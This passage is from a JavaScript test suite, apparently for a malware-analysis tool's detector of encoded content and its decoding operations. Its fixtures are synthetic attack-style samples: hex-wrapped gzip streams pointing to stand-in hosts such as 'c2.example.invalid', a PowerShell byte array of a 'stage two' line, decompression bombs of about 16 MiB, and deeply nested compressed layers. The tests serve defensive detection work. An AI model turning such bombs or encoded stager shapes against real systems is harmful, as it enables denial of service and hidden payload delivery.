    for (const after of ['bad', 'fed', 'ab', 'c']) {
      let w = wrap(hex, 76);
      if (hex.length % 76 === 0) w = wrap(hex.slice(0, -38), 76);
      const { findings } = await scan('payload:\n' + w + after + '\n');
      assert.ok(holds(findings, 'c2.example.invalid'), name + ' then ' + JSON.stringify(after));
    }
  }
  // A stream that ends on a full line, then a two-digit line that is not
  // the block's: the stream is read without it.
  let whole = null;
  for (let k = 0; k < 400 && !whole; k++) {
    const x = zlib.gzipSync(Buffer.from(SCRIPT + crypto.randomBytes(k).toString('hex'))).toString('hex');
    if (x.length % 76 === 0) whole = x;
  }
  assert.ok(whole, 'a stream whose hex ends on a full line');
  for (const after of ['ab', 'be', '42']) {
    const { findings } = await scan('payload:\n' + wrap(whole, 76) + after + '\n');
    assert.ok(holds(findings, URL), 'full lines then ' + after);
    const layer = flat(findings).find(f => f.encoding === 'gzip');
    assert.ok(layer && !/cut short/.test(layer.hint || ''), 'read whole, not as a stream cut short: ' + (layer && layer.hint));
  }
  // A last line of one byte after full lines is the block's.
  let h = null;
  for (let k = 0; k < 400 && !h; k++) {
    const x = zlib.gzipSync(Buffer.from(SCRIPT + crypto.randomBytes(k).toString('hex'))).toString('hex');
    if (x.length % 76 === 2) h = x;
  }
  assert.ok(h, 'a stream whose hex leaves one byte on its last line');
  const { findings } = await scan('payload:\n' + wrap(h, 76));
  assert.ok(holds(findings, URL), 'one byte on the last line');
});

test('wrapped hex: a two-digit line after a block of text is not the block\'s (every last line reads as without it)', async () => {
  // A block of whole lines of hex of text, then each of the 256 possible
  // two-digit lines: the indicators are those of the block alone.
  const MK = 'http://example.invalid/loupe-tail';
  let t = '';
  let hex = '';
  for (let pad = 0; pad < 40; pad++) {
    t = ' '.repeat(pad) + 'The next stage is fetched from the address below when the job runs on the host: ' + MK;
    hex = Buffer.from(t).toString('hex');
    if (hex.length % 64 === 0) break;
  }
  assert.equal(hex.length % 64, 0, 'the block is whole lines');
  const block = 'Page data:\n' + wrap(hex, 64);
  const iocsOf = (findings) => [...new Set(flat(findings).flatMap(f => (f.iocs || []).map(i => i.url)))].sort().join(' ');
  const alone = iocsOf((await scan(block)).findings);
  assert.ok(new Set(alone.split(' ')).has(MK), 'the block alone gives the URL: ' + alone);
  const off = [];
  for (let v = 0; v < 256; v++) {
    const line = v.toString(16).padStart(2, '0');
    const got = iocsOf((await scan(block + line + '\n')).findings);
    if (got !== alone) off.push(line + ':' + got);
  }
  assert.deepEqual(off, [], 'no last line changes what the block gives');
});

test('wrapped hex: a stream that needs its one-byte last line takes it (gzip and zlib)', async () => {
  for (const [name, z] of [['gzip', zlib.gzipSync], ['zlib', zlib.deflateSync]]) {
    let h = null;
    for (let k = 0; k < 400 && !h; k++) {
      const x = z(Buffer.from(SCRIPT + crypto.randomBytes(k).toString('hex'))).toString('hex');
      if (x.length % 76 === 2) h = x;
    }
    assert.ok(h, name + ': a stream whose hex leaves one byte on its last line');
    const { findings } = await scan('payload:\n' + wrap(h, 76));
    assert.ok(holds(findings, URL), name + ': the URL comes back');
    const layer = flat(findings).find(f => f.encoding === name);
    assert.ok(layer && !/cut short/.test(layer.hint || ''), name + ': read whole: ' + (layer && layer.hint));
    const top = flat(findings).find(f => f.type === 'encoded-content' && f.encoding === 'Hex');
    assert.ok(top && top.length === wrap(h, 76).length - 1, name + ': the block spans its last line');
  }
});

test('wrapped hex: a cut stream and a two-digit line after it are charged once (a later carrier is read)', async () => {
  // About 16 MiB of text in zlib, cut by 6 bytes and more, in wrapped hex
  // of whole lines, then a line `00`, then a byte array of gzip of a
  // PowerShell line. The stream is inflated without the line (cut) and
  // with it (not whole): one of the two readings is charged to the
  // file's 32 MiB, and the byte array is inflated.
  let z = zlib.deflateSync(Buffer.alloc((16 << 20) - 4096, 'The quick brown fox jumps over the lazy dog. '), { level: 9 });
  z = z.subarray(0, z.length - 6);
  z = z.subarray(0, z.length - (z.length % 32));
  const hex = wrap(z.toString('hex'), 64);
  const url = 'http://example.invalid/loupe-after-cut';
  const g = zlib.gzipSync(Buffer.from(('Write-Host "stage two"; $u = "' + url + '"; ').repeat(800)));
  const arr = '$b=[byte[]](' + Array.from(g, b => '0x' + b.toString(16).padStart(2, '0')).join(',') + ')\n';
  for (const tail of ['', '00\n']) {
    const text = 'Dump:\n' + hex + tail + '\nConfig blob:\n' + arr;
    const det = new L.EncodedContentDetector();
    const findings = await det.scan(L.lfNormalize(text), new TextEncoder().encode(text), { fileType: 'txt', formatTag: 'plaintext' });
    const fb = det._finderBudget;
    assert.ok(holds(findings, url), (tail ? 'with' : 'without') + ' the line: the byte array is read');
    assert.ok(!fb.inflateRefused, (tail ? 'with' : 'without') + ' the line: nothing refused');
    assert.ok(fb.inflated < 17 << 20, (tail ? 'with' : 'without') + ' the line: inflated once, ' + fb.inflated + ' bytes');
  }
});

test('hostile: wrapped bombs that need their last line, and text that starts like zlib nested deep, are bounded', async () => {
  // A 16 MiB bomb whose hex leaves one byte on its last line: inflated
  // without the line (cut) and with it; three of them pass the file's
  // inflate total.
  let h = null;
  for (let k = 0; k < 400 && !h; k++) {
    const x = zlib.gzipSync(Buffer.concat([Buffer.alloc(16 << 20, 0x41), crypto.randomBytes(k % 64)]), { level: 9 }).toString('hex');
    if (x.length % 76 === 2) h = x;
  }
  assert.ok(h, 'a bomb whose hex leaves one byte on its last line');
  const w = wrap(h, 76);
  const r = await scan([w, w, w].join('\n'));
  assert.ok(r.ms < 8000, 'three wrapped bombs: ' + r.ms + ' ms');
  // gzip of `x^…` text holding Base64 of gzip of `x^…` text, 12 deep.
  let t = 'x^ ' + URL + '\n';
  for (let i = 0; i < 12; i++) t = 'x^' + i + ' = "' + zlib.gzipSync(Buffer.from(t)).toString('base64') + '";\n';
  const n = await scan(t);
  assert.ok(n.ms < 3000, 'nested 12 deep: ' + n.ms + ' ms');
  // 2,000 gzips of a broken zlib stream (78 9C, then noise): no layer of noise.
  const broken = Array.from({ length: 2000 }, () => 'p = "' + zlib.gzipSync(Buffer.concat([Buffer.from([0x78, 0x9c]), crypto.randomBytes(200)])).toString('base64') + '"').join('\n');
  const b = await scan(broken);
  assert.ok(b.ms < 5000, 'broken nested zlib: ' + b.ms + ' ms');
});

// ── Scratchpad operations ────────────────────────────────────────────────

test('scratchpad: From Base32, From Base58 and From Base85 decode, and Base58 is bounded', () => {
  const O = L.ScratchOps;
  const run = (id, input, params) => O.BY_ID.get(id).run(input, O.defaults(O.BY_ID.get(id), params || {}));
  const b = Buffer.from('Hello, world! ' + URL);
  assert.equal(Buffer.from(run('from-base32', b32(b).toLowerCase()).bytes).toString(), b.toString());
  assert.equal(Buffer.from(O._base58Decode('StV1DL6CwTryKyV', 'bitcoin').bytes).toString(), 'hello world');
  assert.equal(Buffer.from(O._base58Decode('1112', 'bitcoin').bytes).toString('hex'), '00000001');
  assert.equal(Buffer.from(O._base85Decode('<~87cURD]i,"Ebo80~>', 'ascii85').bytes).toString(), 'Hello World!');
  assert.equal(Buffer.from(O._base85Decode('z', 'ascii85').bytes).toString('hex'), '00000000');
  assert.equal(Buffer.from(O._base85Decode('HelloWorld', 'z85').bytes).toString('hex'), '864fd26fb559f75b');
  assert.throws(() => O._base58Decode('2'.repeat(9000), 'bitcoin'), /longer than/);
  assert.throws(() => O._base85Decode('s8W-"', 'ascii85'), /more than four bytes/);
  assert.throws(() => O._base32Decode('MZXW6===MZ', 'std', false), /padding/);
  const t0 = Date.now();
  O._base58Decode('z'.repeat(8192), 'bitcoin');
  O._base85Decode('u'.repeat(1 << 20), 'z85', true);
  O._base32Decode('A'.repeat(4 << 20), 'std', false);
  assert.ok(Date.now() - t0 < 3000, 'bounded');
});

test('scratchpad: Auto lays down From Base32 for a whole-file Base32 text', async () => {
  const a = await L.ScratchRecipe.auto(L.ScratchOps.text(b32(Buffer.from(SCRIPT))));
  assert.ok(a.steps.some(s => s.op === 'from-base32'), JSON.stringify(a.steps.map(s => s.op)));
});
